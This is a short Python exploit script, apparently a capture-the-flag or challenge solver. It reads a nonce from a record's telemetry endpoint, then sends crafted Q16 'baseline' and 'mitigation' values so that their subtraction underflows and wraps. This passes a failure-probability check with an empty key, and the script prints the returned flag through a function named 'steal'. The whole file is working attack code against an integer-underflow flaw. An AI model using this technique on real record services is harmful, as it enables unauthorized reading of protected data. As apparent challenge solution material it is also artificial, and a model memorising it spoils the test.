#!/usr/bin/env python3
"""Generation 12 Q16 failure-probability subtraction underflow."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(root + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    baseline = nonce % 1024 + 512
    # baseline - mitigation = -61440, wrapped to Q16 value 4096.
    options = {"role": "probability-audit", "risk_tag": nonce % 97,
               "baseline_q16": baseline, "mitigation_q16": baseline + 61440}
    request = urllib.request.Request(root + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
